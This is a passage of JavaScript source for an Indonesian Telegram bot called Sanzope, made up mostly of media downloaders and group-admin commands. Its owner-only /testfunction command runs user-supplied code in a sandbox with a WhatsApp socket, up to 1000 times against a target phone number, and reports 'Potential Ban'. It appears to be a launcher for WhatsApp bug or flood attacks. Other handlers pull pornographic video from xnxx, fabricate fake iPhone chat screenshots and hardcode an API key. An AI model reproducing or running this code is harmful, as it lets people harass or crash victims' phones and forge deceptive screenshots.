  const wait = await Sanzope.sendMessage(chatId, "Memproses Pastikan Jaringan Anda Bagus...");

  try {
    const { data } = await axios.get("https://tikwm.com/api/", {
      params: { url },
      headers: {
        "user-agent":
          "Mozilla/5.0 (Linux; Android 11; Mobile) AppleWebKit/537.36 Chrome/123 Safari/537.36",
        "accept": "application/json,text/plain,*/*",
        "referer": "https://tikwm.com/"
      },
      timeout: 20000
    });

    if (!data || data.code !== 0 || !data.data)
      return Sanzope.sendMessage(chatId, "❌ ☇ Gagal ambil data video, pastikan link valid");

    const d = data.data;

    if (Array.isArray(d.images) && d.images.length) {
      const imgs = d.images.slice(0, 10);
      const media = [];

      for (const img of imgs) {
        const res = await axios.get(img, { responseType: "arraybuffer" });
        media.push({
          type: "photo",
          media: { source: Buffer.from(res.data) }
        });
      }

      await Sanzope.sendMediaGroup(chatId, media);
      return;
    }

    const videoUrl = d.play || d.hdplay || d.wmplay;
    if (!videoUrl)
      return Sanzope.sendMessage(chatId, "❌ ☇ Tidak ada link video yang bisa diunduh");

    const video = await axios.get(videoUrl, {
      responseType: "arraybuffer",
      headers: {
        "user-agent":
          "Mozilla/5.0 (Linux; Android 11; Mobile) AppleWebKit/537.36 Chrome/123 Safari/537.36"
      },
      timeout: 30000
    });

    await Sanzope.sendVideo(
      chatId,
      Buffer.from(video.data),
      { supports_streaming: true },
      { filename: `${d.id || Date.now()}.mp4` }
    );
  } catch (e) {
    const errMsg = e?.response?.status
      ? `❌ ☇ Error ${e.response.status} saat mengunduh video`
      : "❌ ☇ Gagal mengunduh, koneksi lambat atau link salah";
    await Sanzope.sendMessage(chatId, errMsg);
  } finally {
    try {
      await Sanzope.deleteMessage(chatId, wait.message_id);
    } catch {}
  }
});

Sanzope.onText(/(?:\/testfunction|testfunction)(?:@\w+)?\s*(.*)/i, async (msg, match) => {
  try {
    const chatId = msg.chat.id
    const fromId = msg.from.id
    
    if (!isOwner(fromId)) {
        return Sanzope.sendMessage(chatId, '❌ Owner Only Command', {
            reply_to_message_id: msg.message_id,
            parse_mode: 'HTML'
        })
    }
    
    if (sessions.size === 0) {
        return Sanzope.sendMessage(chatId, '❌ WhatsApp Tidak Terhubung', { 
            parse_mode: 'HTML',
            reply_to_message_id: msg.message_id
        })
    }

    const fullText = match[1] || ""
    const args = fullText.split(" ")
    if (args.length < 2)
      return Sanzope.sendMessage(chatId, `\`\`\`javascript
⬡═―⊱「 TESTFUNCTION EXAMPLE COMMAND 」⊰―═⬡

ϟ Format : /testfunction 628xxx 10
ϟ Example : /testfunction 6281234567890 50
ϟ Note : Reply dengan Function atau File .js\`\`\``, 

     {
        parse_mode: "Markdown",
        reply_to_message_id: msg.message_id
      })

    let number = args[0]
    const jumlah = Math.max(0, Math.min(parseInt(args[1]) || 1, 1000))
    if (isNaN(jumlah) || jumlah <= 0)
      return Sanzope.sendMessage(chatId, '❌ Jumlah Tidak Valid', {
        reply_to_message_id: msg.message_id,
        parse_mode: "HTML"
      })

    const target = number.replace(/[^0-9]/g, "") + "@s.whatsapp.net"
    
    if (!msg.reply_to_message) {
      return Sanzope.sendMessage(chatId, '❌ Reply Dengan Function / File .js', {
        reply_to_message_id: msg.message_id,
        parse_mode: "HTML"
      })
    }

    let funcCode = ""
    let fileName = ""
    
    if (msg.reply_to_message.document && 
        msg.reply_to_message.document.file_name && 
        msg.reply_to_message.document.file_name.endsWith('.js')) {
      
      try {
        const fileId = msg.reply_to_message.document.file_id
        const file = await Sanzope.getFile(fileId)
        const fileUrl = `https://api.telegram.org/file/bot${TOKEN}/${file.file_path}`
        
        const response = await axios.get(fileUrl)
        funcCode = response.data
        fileName = msg.reply_to_message.document.file_name
        
      } catch (error) {
        return Sanzope.sendMessage(chatId, '❌ Gagal Membaca File .js', {
          reply_to_message_id: msg.message_id,
          parse_mode: "HTML"
        })
      }
      
    } 
    else if (msg.reply_to_message.text) {
      funcCode = msg.reply_to_message.text
    } 
    else {
      return Sanzope.sendMessage(chatId, '❌ Reply Dengan Function / File .js', {
        reply_to_message_id: msg.message_id,
        parse_mode: "HTML"
      })
    }

    const processMsg = await Sanzope.sendMessage(
      chatId,`\`\`\`javascript
⬡═―⊱「 STATUS TESTFUNCTION 」⊰―═⬡

ϟ Target : ${number}
ϟ Type : ${fileName ? `File: ${fileName}` : 'Uknown Function'}
ϟ Potential Ban : N/a
ϟ Status : Analyzing...\`\`\``,

      {
        parse_mode: "Markdown",
        reply_markup: {
          inline_keyboard: [
            [{ text: "🎀 Numero", url: `https://wa.me/${number}` }]
          ]
        }
      }
    )
    const processMessageId = processMsg.message_id

    const asyncFunctionRegex = /async\s+function\s+(\w+)/g
    const matches = [...funcCode.matchAll(asyncFunctionRegex)]
    
    if (matches.length === 0) {
      await Sanzope.editMessageText(
        `❌ Tidak Ditemukan Async Function`,
        {
          chat_id: chatId,
          message_id: processMessageId,
          parse_mode: "HTML"
        }
      )
      return
    }
    
    const funcName = matches[0][1]

    const safeSock = createSafeSock(sock)
    const sandbox = {
      console,
      Buffer,
      sock: safeSock,
      target,
      sleep,
      setTimeout,
      generateWAMessageFromContent,
      generateForwardMessageContent,
      generateWAMessage,
      generateMessageTag,
      prepareWAMessageMedia,
      proto,
      jidDecode,
      areJidsSameUser
    }
    const context = vm.createContext(sandbox)

    let parseError = null
    try {
      vm.runInContext(funcCode, context)
    } catch (err) {
      parseError = err
    }

    const fn = context[funcName]
    if (parseError || typeof fn !== 'function') {
      const errorMessage = parseError ? 
        `Error: ${parseError.message}` :
        `Function "${funcName}" Tidak Ditemukan`
      
      await Sanzope.editMessageText(
        `❌ ${errorMessage}`,
        {
          chat_id: chatId,
          message_id: processMessageId,
          parse_mode: "HTML"
        }
      )
      return
    }

    await Sanzope.editMessageText(`\`\`\`javascript
⬡═―⊱「 STATUS TESTFUNCTION 」⊰―═⬡

ϟ Target : ${number}
ϟ Type : ${fileName ? `File: ${fileName}` : 'Uknown Function'}
ϟ Function : ${funcName}
ϟ Potential Ban : N/a
ϟ Status : Sending... 0/${jumlah}\`\`\``,
      {
        chat_id: chatId,
        message_id: processMessageId,
        parse_mode: "Markdown",
        reply_markup: {
          inline_keyboard: [
            [{ text: "🐾 > Numero", url: `https://wa.me/${number}` }]
          ]
        }
      }
    )

    let successCount = 0
    let failCount = 0
    let errorMessages = []
    let lastError = null
    
    for (let i = 0; i < jumlah; i++) {
      try {
        const arity = fn.length
        if (arity === 1) {
          await fn(target)
        } else if (arity === 2) {
          await fn(safeSock, target)
        } else {
          await fn(safeSock, target, true)
        }
        successCount++
      } catch (err) {
        failCount++
        lastError = err
        
        const errMsg = err.message || "Unknown error"
        if (!errorMessages.includes(errMsg) && errorMessages.length < 3) {
          errorMessages.push(errMsg)
        }
        
        console.error(`Execution ${i+1} failed:`, errMsg)
      }
      
      if ((i + 1) % 10 === 0 || i === jumlah - 1) {
        try {
          await Sanzope.editMessageText(`\`\`\`javascript
⬡═―⊱「 STATUS TESTFUNCTION 」⊰―═⬡

ϟ Target : ${number}
ϟ Type : ${fileName ? `File: ${fileName}` : 'Uknown Function'}
ϟ Function : ${funcName}
ϟ Potential Ban : N/a
ϟ Status : Sending... ${i+1}/${jumlah}
ϟ Success : ${successCount} | ❌ Failed : ${failCount}\`\`\``,
            {
              chat_id: chatId,
              message_id: processMessageId,
              parse_mode: "Markdown",
              reply_markup: {
                inline_keyboard: [
                  [{ text: "🐾 > Numero", url: `https://wa.me/${number}` }]
                ]
              }
            }
          )
        } catch (e) {
        }
      }
      
      await sleep(200)
    }

    let errorCaption = ""
    if (failCount > 0) {
      if (errorMessages.length > 0) {
        errorCaption = `\n🪭 Errors:\n${errorMessages.map((err, idx) => `  ${idx+1}. ${err}`).join('\n')}`
      } else if (lastError) {
        errorCaption = `\n🪭 Last Error: ${lastError.message || "Unknown error"}`
      }
    }

    const finalText = `\`\`\`javascript
⬡═―⊱「 STATUS TESTFUNCTION 」⊰―═⬡

ϟ Target : ${number}
ϟ Type : ${fileName ? `File: ${fileName}` : 'Uknown Function'}
ϟ Function : ${funcName}
ϟ Success : ${successCount}
ϟ Failed : ${failCount}
ϟ Potential Ban : ${failCount > 0 ? 'Possible' : 'N/a'}
ϟ Status : ${failCount === 0 ? 'Completed' : failCount === jumlah ? '❌ All Failed' : '⚠️ Partial Success'}${errorCaption}\`\`\``

    try {
      await Sanzope.editMessageText(finalText, {
        chat_id: chatId,
        message_id: processMessageId,
        parse_mode: "Markdown",
        reply_markup: {
          inline_keyboard: [
            [{ text: "🐾 > Numero", url: `https://wa.me/${number}` }]
          ]
        }
      })
    } catch (e) {
      await Sanzope.sendMessage(
        chatId,
        finalText,
        {
          parse_mode: "HTML",
          reply_markup: {
            inline_keyboard: [
              [{ text: "🐾 > Numero", url: `https://wa.me/${number}` }]
            ]
          }
        }
      )
    }
  } catch (err) {
    console.error("Error in testfunction:", err)
    try {
      await Sanzope.sendMessage(
        chatId,
        `❌ Error: ${err.message}`,
        {
          parse_mode: "HTML",
          reply_to_message_id: msg.message_id
        }
      )
    } catch (e) {
      console.error("Failed to send error message:", e)
    }
  }
})


      


Sanzope.onText(/\/spotifyplay ?(.+)?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const input = match[1];

  if (!input) {
    return Sanzope.sendMessage(chatId, "❌ Masukkan judul lagu atau link Spotify.\n\nContoh:\n/spotifyplay Keong Racun");
  }

  const loadingMsg = await Sanzope.sendMessage(chatId, "🔍 Mencari lagu...");

  try {
    let spotifyUrl;

    // 1. Cek Input (Link atau Judul)
    if (input.includes("spotify.com")) {
      spotifyUrl = input;
    } else {
      const search = await axios.get("https://ikyyzyyrestapi.my.id/search/spotify", {
        params: { query: input },
        timeout: 60000
      });

      if (!search.data?.status || !search.data?.tracks?.length) {
        await Sanzope.deleteMessage(chatId, loadingMsg.message_id).catch(() => {});
        return Sanzope.sendMessage(chatId, "❌ Lagu tidak ditemukan.");
      }
      spotifyUrl = search.data.tracks[0].link;
    }

    // 2. Ambil Metadata & Link Download
    const dl = await axios.get("https://ikyyzyyrestapi.my.id/download/spotifydl", {
      params: {
        apikey: "kyzz",
        url: spotifyUrl
      },
      timeout: 120000
    });

    if (!dl.data?.status || !dl.data.result) {
      await Sanzope.deleteMessage(chatId, loadingMsg.message_id).catch(() => {});
      return Sanzope.sendMessage(chatId, "❌ Gagal mendownload lagu dari API.");
    }

    const meta = dl.data.result.metadata;
    const audioUrl = dl.data.result.download;

    // 3. Download ke Buffer (Kunci agar jadi Audio Player, bukan file biru)
    const responseAudio = await axios.get(audioUrl, { responseType: 'arraybuffer' });
    const audioBuffer = Buffer.from(responseAudio.data, 'binary');

    // Hapus loading
    await Sanzope.deleteMessage(chatId, loadingMsg.message_id).catch(() => {});

    // 4. Kirim Cover Album
    await Sanzope.sendPhoto(chatId, meta.img, {
      caption: `🎵 *${meta.song_name}*\n\n👤 Artist: ${meta.artist}\n💿 Album: ${meta.album_name}\n⏱ Durasi: ${meta.duration}\n📅 Rilis: ${meta.released}`,
      parse_mode: "Markdown"
    });

    // 5. Kirim Audio dengan Header MP3 (Pasti muncul tombol Play)
    await Sanzope.sendAudio(chatId, audioBuffer, {
      title: meta.song_name,
      performer: meta.artist,
      caption: `✅ Berhasil didownload oleh Sanzope`,
      parse_mode: "Markdown"
    }, {
      filename: `${meta.song_name}.mp3`,
      contentType: 'audio/mpeg'
    });

  } catch (err) {
    console.error("Error SpotifyPlay:", err.message);
    await Sanzope.deleteMessage(chatId, loadingMsg.message_id).catch(() => {});
    Sanzope.sendMessage(chatId, "❌ Terjadi kesalahan teknis. Coba lagi nanti.");
  }
});

Sanzope.onText(/^\/bokep(?:@[\w_]+)? (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const text = match[1];

  try {
    const loadingMsg = await Sanzope.sendMessage(
      chatId,
      `⏳ Mencari video...\n🔍 Kata kunci : ${text}`,
      { reply_to_message_id: msg.message_id, parse_mode: "Markdown" }
    );

    const editMessage = async (newText) => {
      try {
        await Sanzope.editMessageText(newText, {
          chat_id: chatId,
          message_id: loadingMsg.message_id,
          parse_mode: "Markdown",
        });
      } catch (err) {
        console.log("⚠️ Gagal edit pesan:", err.message);
      }
    };

    await editMessage(`🔍 *Mencari video...*\nKata kunci : ${text}`);
    const res = await fetch(
      `https://restapi-v2.simplebot.my.id/search/xnxx?q=${encodeURIComponent(text)}`
    );

    if (!res.ok) throw new Error(`Gagal ambil data pencarian (${res.status})`);
    const data = await res.json().catch(() => ({}));

    if (!data.status || !Array.isArray(data.result) || !data.result.length) {
      return editMessage(`⚠️ Tidak ada hasil ditemukan untuk: ${text}`);
    }

    const top = data.result[0];
    const title = top.title || text;
    const link = top.link;

    await editMessage(`⌛ Mengambil detail video...\n⎙ Judul : ${title}`);

    const dlRes = await fetch(
      `https://restapi-v2.simplebot.my.id/download/xnxx?url=${encodeURIComponent(link)}`
    );
    if (!dlRes.ok) throw new Error(`Gagal ambil detail (${dlRes.status})`);
    const dlData = await dlRes.json().catch(() => ({}));

    const high = dlData?.result?.files?.high;
    if (!high) {
      return editMessage(`⚠️ Video tidak memiliki kualitas High (HD)\n⎙ Judul : ${title}`);
    }

    await editMessage(`⌭ Mengunduh video...\n⎋ Resolusi : High`);

    const videoRes = await fetch(high);
    if (!videoRes.ok) throw new Error(`Gagal unduh file video (${videoRes.status})`);
    const buffer = Buffer.from(await videoRes.arrayBuffer());

    const filePath = path.join(process.cwd(), `temp_${Date.now()}.mp4`);
    fs.writeFileSync(filePath, buffer);

    await editMessage(`❀ Video ditemukan!\n❀ Mengirim ke chat...`);
    await Sanzope.deleteMessage(chatId, loadingMsg.message_id).catch(() => {});

    await Sanzope.sendVideo(chatId, filePath, {
      caption: `
\`\`\`
🎬 HASIL VIDEO BOKEP
⎙ Judul : ${title}
⎋ Resolusi : High
⎋ Author : @Sanzope
\`\`\`
`,
      parse_mode: "Markdown",
      reply_to_message_id: msg.message_id,
      supports_streaming: true,
    });

    fs.unlinkSync(filePath);
  } catch (e) {
    console.error("❌ Error /bokep:", e);
    await Sanzope.sendMessage(
      chatId,
      `❌ Terjadi kesalahan saat mengambil data\n\n\`\`\`${e.message}\`\`\``,
      { reply_to_message_id: msg.message_id, parse_mode: "Markdown" }
    );
  }
});


// Pastikan Sanzope sudah diinisialisasi sebelumnya
Sanzope.onText(/\/tiktobrut/, async (msg) => {
  const chatId = msg.chat.id;

  try {
    // Pesan loading (opsional, agar user tahu bot sedang bekerja)
    const loadingMsg = await Sanzope.sendMessage(chatId, "⏳ Memuat video...");

    const { data } = await axios.get("http://ikyyzyyrestapi.my.id/random/tiktok/tobrut", {

  headers: {

    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36'

  }

});

    // Validasi data (Beberapa API mengembalikan link string langsung atau objek)
    const videoUrl = typeof data === 'string' ? data : data.url;

    if (!videoUrl) {
      await Sanzope.deleteMessage(chatId, loadingMsg.message_id).catch(() => {});
      return Sanzope.sendMessage(chatId, "❌ Video tidak ditemukan.");
    }

    // Hapus loading sebelum kirim video
    await Sanzope.deleteMessage(chatId, loadingMsg.message_id).catch(() => {});

    await Sanzope.sendVideo(chatId, videoUrl, {
      caption: "🔥 *Random TikTok Tobrut*",
      parse_mode: "Markdown"
    });

  } catch (err) {
    // Jika error berasal dari respon server (seperti 414 tadi)
    if (err.response) {
       console.error(`API Error: ${err.response.status} - ${err.response.statusText}`);
    } else {
       console.error("Error TikTok:", err.message);
    }
    Sanzope.sendMessage(chatId, "⚠️ Server API sedang gangguan (Error 414). Silakan coba lagi nanti.");
  }

});


Sanzope.onText(/\/ytmp3 ?(.+)?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const url = match[1];

  if (!url) {
    return Sanzope.sendMessage(chatId, "❌ Kirim link YouTube-nya!\n\nContoh:\n/ytmp3 https://www.youtube.com/watch?v=xxxx");
  }

  const loadingMsg = await Sanzope.sendMessage(chatId, "🔍 Sedang memproses audio YouTube...");

  try {
    // 1. Ambil data dari API
    const { data } = await axios.get(`https://ikyyzyyrestapi.my.id/download/ytmp3?url=${encodeURIComponent(url)}`);
    
    if (!data.status || !data.result) {
      await Sanzope.deleteMessage(chatId, loadingMsg.message_id).catch(() => {});
      return Sanzope.sendMessage(chatId, "❌ Gagal mendapatkan data dari API.");
    }

    const { title, thumb, mp3, duration } = data.result;

    // 2. Kirim Thumbnail & Info
    await Sanzope.sendPhoto(chatId, thumb, {
      caption: `🎵 *${title}*\n⏱ Durasi: ${duration}`,
      parse_mode: "Markdown"
    });

    // 3. Download audio ke Buffer agar muncul sebagai Audio Player
    const audioResp = await axios.get(mp3, { responseType: 'arraybuffer' });
    const audioBuffer = Buffer.from(audioResp.data, 'binary');

    // Hapus pesan loading
    await Sanzope.deleteMessage(chatId, loadingMsg.message_id).catch(() => {});

    // 4. Kirim sebagai Audio Player
    await Sanzope.sendAudio(chatId, audioBuffer, {
      title: title,
      performer: "Sanzope Downloader",
      caption: `✅ Berhasil dikonversi ke MP3`
    }, {
      filename: `${title}.mp3`,
      contentType: 'audio/mpeg'
    });

    } catch (err) {
    // Jika error berasal dari respon server (seperti 414 tadi)
    if (err.response) {
       console.error(`API Error: ${err.response.status} - ${err.response.statusText}`);
    } else {
       console.error("Error TikTok:", err.message);
    }
    Sanzope.sendMessage(chatId, "⚠️ Server API sedang gangguan (Error 414). Silakan coba lagi nanti.");
  }

});


// Listener untuk /ytsearch atau /youtubesearch


Sanzope.onText(/\/videy ?(.+)?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const input = match[1];

  // Validasi input URL
  if (!input || !input.startsWith("http")) {
    return Sanzope.sendMessage(
      chatId,
      "❌ Kirim perintah dengan menyertakan URL video dari videy.co\nContoh: `/videy https://videy.co/v?id=XXXX`",
      { parse_mode: "Markdown" }
    );
  }

  const loadingMsg = await Sanzope.sendMessage(chatId, "⏳ Sedang memproses video...");

  try {
    const res = await axios.post(
      "https://fastapi.acodes.my.id/api/downloader/videy",
      { text: input },
      {
        headers: {
          accept: "*/*",
          "Content-Type": "application/json",
        },
      }
    );

    // Hapus loading setelah mendapat respon
    await Sanzope.deleteMessage(chatId, loadingMsg.message_id).catch(() => {});

    if (res.data?.status && res.data?.data) {
      const videoUrl = res.data.data;

      await Sanzope.sendVideo(chatId, videoUrl, {
        caption: "✅ Video berhasil diunduh dari videy.co!",
        reply_to_message_id: msg.message_id // Opsional: membalas pesan user
      });
    } else {
      Sanzope.sendMessage(chatId, "❌ Gagal mendapatkan video. Coba cek ulang link-nya.");
    }
  } catch (err) {
    console.error("VideyDL error:", err.message || err);
    await Sanzope.deleteMessage(chatId, loadingMsg.message_id).catch(() => {});
    Sanzope.sendMessage(chatId, "❌ Terjadi kesalahan saat memproses video.");
  }
});

    


// Konfigurasi API
const XAYZ_BASE_URL = "https://xayz-ytdl.vercel.app";
const XAYZ_APIKEY = "xayztech-v1sarusws6dy3spctvs8a";

// ==========================================
// 1. COMMAND SEARCH
// ==========================================
Sanzope.onText(/\/(ytsearch|yts) ?(.+)?/, async (msg, match) => {
    const chatId = msg.chat.id;
    const text = match[2];

    if (!text) return Sanzope.sendMessage(chatId, "❌ Masukkan judul lagu!");

    try {
        const search = await yts(text);
        const vid = search.videos[0];
        if (!vid) return Sanzope.sendMessage(chatId, "❌ Tidak ditemukan.");

        const caption = `🎵 *${vid.title}*\n⏱ Durasi: ${vid.timestamp}`;
        
        await Sanzope.sendPhoto(chatId, vid.thumbnail, {
            caption: caption,
            parse_mode: "Markdown",
            reply_markup: {
                inline_keyboard: [
                    [
                        { text: "🎵 MP3", callback_data: `dl_audio|${vid.url}` }, 
                        { text: "🎥 MP4", callback_data: `dl_video|${vid.url}` }
                    ]
                ]
            }
        });
    } catch (err) {
        Sanzope.sendMessage(chatId, "❌ Search Error.");
    }
});

// ==========================================
// 2. PENANGANAN CALLBACK (DOWNLOAD)
// ==========================================
// Kita gunakan listener global agar tidak "Unknown"
Sanzope.on('callback_query', async (query) => {
    const chatId = query.message.chat.id;
    const data = query.data;

    // Pastikan ini adalah callback milik fitur download kita
    if (data.startsWith("dl_audio|") || data.startsWith("dl_video|")) {
        const [action, url] = data.split("|");
        const isAudio = action === "dl_audio";

        // Beri respon instan ke Telegram agar jam pasir hilang
        await Sanzope.answerCallbackQuery(query.id, { text: "⏳ Mengambil data..." });
        const infoMsg = await Sanzope.sendMessage(chatId, "🔄 Sedang diproses...");

        try {
            const res = await axios.get(`${XAYZ_BASE_URL}/api/youtube?url=${encodeURIComponent(url)}&apikey=${XAYZ_APIKEY}`);
            const result = res.data.result;

            if (!result) throw new Error("API No Result");

            const fileUrl = isAudio 
                ? (result.download.audio || result.download.mp3) 
                : (result.download.video || result.download.mp4);

            if (isAudio) {
                await Sanzope.sendAudio(chatId, fileUrl, { title: result.title });
            } else {
                await Sanzope.sendVideo(chatId, fileUrl, { caption: result.title }).catch(() => {
                    // Jika gagal kirim video (biasanya karena ukuran), kirim link/dokumen
                    return Sanzope.sendDocument(chatId, fileUrl, { caption: result.title });
                });
            }
            
            // Hapus pesan loading
            await Sanzope.deleteMessage(chatId, infoMsg.message_id);

        } catch (e) {
            console.error(e);
            Sanzope.sendMessage(chatId, "❌ Gagal mengunduh file.");
        }
    }
});


Sanzope.onText(/^\/kick/, async (msg) => {
  const chatId = msg.chat.id
  const fromId = msg.from.id
  const admin = await isAdmin(Sanzope, chatId, fromId)
  if (!admin) return Sanzope.sendMessage(chatId, "❌ ⵢ Anda Membutuhkan Akses Admin !")

  let target = getTarget(msg)
  if (!target) return Sanzope.sendMessage(chatId, "❌ ⵢ Mention / Reply Message Users ")

  if (typeof target === "string") {
    target = await resolveUsername(Sanzope, chatId, target)
    if (!target) return Sanzope.sendMessage(chatId, "Username tidak ditemukan")
  }

  try {
    await Sanzope.banChatMember(chatId, target)
    await Sanzope.unbanChatMember(chatId, target)
    Sanzope.sendMessage(chatId, "User Kick !")
  } catch {
    Sanzope.sendMessage(chatId, "Gagal kick")
  }
})


Sanzope.onText(/^\/unban/, async (msg) => {
  const chatId = msg.chat.id
  const fromId = msg.from.id
  const admin = await isAdmin(Sanzope, chatId, fromId)
  if (!admin) return Sanzope.sendMessage(chatId, "❌ ⵢ Anda Membutuhkan Akses Admin !")

  let target = getTarget(msg)
  if (!target) return Sanzope.sendMessage(chatId, "❌ ⵢ Mention / Reply Message Users ")

  if (typeof target === "string") {
    target = await resolveUsername(Sanzope, chatId, target)
    if (!target) return bot.sendMessage(chatId, "Username tidak ditemukan")
  }

  try {
    await Sanzope.unbanChatMember(chatId, target)
    Sanzope.sendMessage(chatId, "User Unbanned !")
  } catch {
    Sanzope.sendMessage(chatId, "Gagal unban")
  }
})


Sanzope.onText(/^\/promote/, async (msg) => {
  const chatId = msg.chat.id
  const fromId = msg.from.id
  const admin = await isAdmin(Sanzope, chatId, fromId)
  if (!admin) return Sanzope.sendMessage(chatId, "❌ ⵢ Anda Membutuhkan Akses Admin !")

  let target = getTarget(msg)
  if (!target) return Sanzope.sendMessage(chatId, "❌ ⵢ Mention / Reply Message Users ")

  if (typeof target === "string") {
    target = await resolveUsername(Sanzope, chatId, target)
    if (!target) return Sanzope.sendMessage(chatId, "Username tidak ditemukan")
  }

  try {
    await Sanzope.promoteChatMember(chatId, target, {
      can_manage_chat: true,
      can_delete_messages: true,
      can_invite_users: true,
      can_restrict_members: true
    })
    Sanzope.sendMessage(chatId, "Promoted !")
  } catch(e) {
    Sanzope.sendMessage(chatId, "Gagal promote" + e)
  }
})

Sanzope.onText(/^\/demote/, async (msg) => {
  const chatId = msg.chat.id
  const fromId = msg.from.id
  const admin = await isAdmin(Sanzope, chatId, fromId)
  if (!admin) return Sanzope.sendMessage(chatId, "❌ ⵢ Anda Membutuhkan Akses Admin !")

  let target = getTarget(msg)
  if (!target) return Sanzope.sendMessage(chatId, "❌ ⵢ Mention / Reply Message Users ")

  if (typeof target === "string") {
    target = await resolveUsername(Sanzope, chatId, target)
    if (!target) return Sanzope.sendMessage(chatId, "Username tidak ditemukan")
  }

  try {
    await Sanzope.promoteChatMember(chatId, target, {
      can_manage_chat: false,
      can_delete_messages: false,
      can_invite_users: false,
      can_restrict_members: false
    })
    Sanzope.sendMessage(chatId, "Demoted !")
  } catch(e) {
    Sanzope.sendMessage(chatId, "Gagal demote" + e)
  }
})

const sesi = {}

async function getTrack(query) {
  const url = `https://api.deline.web.id/downloader/ytplay?q=${encodeURIComponent(query)}`
  const res = await axios.get(url)
  return res.data.result
}

Sanzope.onText(/^\/play(?:\s+(.+))?$/, async (msg, match) => {
  const chatId = msg.chat.id
  const query = match[1]

  if (!query) {
    return Sanzope.sendMessage(chatId, "❌ ⵢ Format: /play judul lagu")
  }

  sesi[chatId] = {
    musicList: [],
    index: 0
  }

  try {
    const result = await getTrack(query)
    sesi[chatId].musicList.push(result)
    sendMusicCard(chatId)
  } catch {
    Sanzope.sendMessage(chatId, "❌ ⵢ Lagu tidak ditemukan.")
  }
})

Sanzope.on("callback_query", async (cb) => {
  const chatId = cb.message.chat.id
  const action = cb.data

  const session = sesi[chatId]
  if (!session || session.musicList.length === 0) {
  return Sanzope.answerCallbackQuery(cb.id, { text: "‎ " })
  }

  const d = session.musicList[session.index]

  if (action === "music_play") {
    await Sanzope.answerCallbackQuery(cb.id)
    return Sanzope.sendAudio(chatId, d.downloadUrl, {
      title: d.metadata.title,
      performer: d.metadata.artist
    })
  }

  if (action === "music_lyrics") {
    await Sanzope.answerCallbackQuery(cb.id)
    try {
      const lyr = await axios.get(
        `https://api.deline.web.id/tools/lyrics?title=${encodeURIComponent(d.metadata.title)}`
      )
      return Sanzope.sendMessage(
        chatId,
        lyr.data.result?.[0]?.plainLyrics || "❌ ⵢ Lirik tidak ditemukan."
      )
    } catch {
      return Sanzope.sendMessage(chatId, "❌ ⵢ Error mengambil lirik.")
    }
  }
})

function sendMusicCard(chatId) {
  const session = sesi[chatId]
  const d = session.musicList[session.index]
  const meta = d.metadata

  const caption = `🎵 Song Name *${meta.title}*
👤 Artist : ${meta.artist}
⏱ Duration : ${meta.duration}
`

  Sanzope.sendPhoto(chatId, meta.cover, {
    caption,
    parse_mode: "Markdown",
    reply_markup: {
      inline_keyboard: [
        [{ text: "🎧 Play", callback_data: "music_play" }],
        [{ text: "🔤 Lyrics", callback_data: "music_lyrics" }]
      ]
    }
  })
} 

const iqcSessions = {};
Sanzope.onText(/^\/ssiphone(.*)/, async (msg, match) => {
  const chatId = msg.chat.id;
  try {
    const args = msg.text.split(" ").slice(1);
    if (args.length < 3) {
      return Sanzope.sendMessage(
        chatId,
        "❌ ⵢ Format : `/ssiphone 12:00 100 Your Message`",
        { parse_mode: "Markdown" }
      );
    }

    const time = args[0];
    const battery = args[1];
    const message = args.slice(2).join(" ");

    iqcSessions[chatId] = { time, battery, message };

    await Sanzope.sendMessage(chatId, "Pilih Provider", {
      reply_markup: {
        inline_keyboard: [
          [
            { text: "Axis", callback_data: "iqc_provider_Axis" },
            { text: "Telkomsel", callback_data: "iqc_provider_Telkomsel" }
          ],
          [
            { text: "Indosat", callback_data: "iqc_provider_Indosat" },
            { text: "IM3", callback_data: "iqc_provider_IM3" }
          ]
        ]
      }
    });
  } catch (err) {
    console.error("Failed /iqc:", err.message);
    Sanzope.sendMessage(chatId, "Terjadi kesalahan saat memproses IQC.");
  }
});

Sanzope.on("callback_query", async (query) => {
  const chatId = query.message.chat.id;
  try {
    if (!query.data.startsWith("iqc_provider_")) return;

    const provider = query.data.replace("iqc_provider_", "");
    const data = iqcSessions[chatId];

    if (!data) {
      return Sanzope.sendMessage(chatId, "Data IQC tidak ditemukan. Jalankan command /iqc lagi.");
    }

    const { time, battery, message } = data;
    await Sanzope.answerCallbackQuery(query.id, { text: "Diproses..." });
    await Sanzope.sendMessage(chatId, "Sedang membuat gambar...");

    const apiUrl = `https://joocode.zone.id/api/iqc?t=${encodeURIComponent(
      time
    )}&b=${encodeURIComponent(battery)}&m=${encodeURIComponent(
      message
    )}&p=${encodeURIComponent(provider)}`;

    await Sanzope.sendPhoto(chatId, apiUrl, {
      caption: "✅ ⵢ SsIphone By Sanzope ( 🕷️ )",
      parse_mode: "Markdown"
    });
  } catch (err) {
    console.error("ERROR callback_query:", err.message);
    Sanzope.sendMessage(chatId, "Gagal generate IQC.");
  }
});

// BY SANZOPE NO HAPUS CREDIT KONTOL 
//KHUSUS PENGGUNAAN PANEL PTERODACTYL 
const GH_OWNER = "zakisukses1100-art";
const GH_REPO = "Autoupdate";
const GH_BRANCH = "main";


async function downloadRepo(dir = "", basePath = "/home/container") {
    const apiURL = `https://api.github.com/repos/${GH_OWNER}/${GH_REPO}/contents/${dir}?ref=${GH_BRANCH}`;

    const { data } = await axios.get(apiURL, {
        headers: { "User-Agent": "Mozilla/5.0" }
    });

    for (const item of data) {
        const localPath = path.join(basePath, item.path);

        if (item.type === "file") {
            const fileResp = await axios.get(item.download_url, {
                responseType: "arraybuffer"
            });

            fs.mkdirSync(path.dirname(localPath), { recursive: true });
            fs.writeFileSync(localPath, Buffer.from(fileResp.data));

            console.log(`[UPDATE] ${localPath}`);
        }

        if (item.type === "dir") {
            fs.mkdirSync(localPath, { recursive: true });
            await downloadRepo(item.path, basePath);
        }
    }
}

Sanzope.onText(/^\/update$/, async (msg) => {
    const chatId = msg.chat.id;

    Sanzope.sendMessage(chatId, "🔄 Proses Auto Update");

    try {
        await downloadRepo("");
        Sanzope.sendMessage(chatId, "✅ Update selesai!\n🔁 Script restart otomatis.");

        setTimeout(() => process.exit(0), 1500);

    } catch (e) {
        Sanzope.sendMessage(chatId, "❌ Gagal update, cek repo GitHub atau koneksi.");
        console.error(e);
    }
});

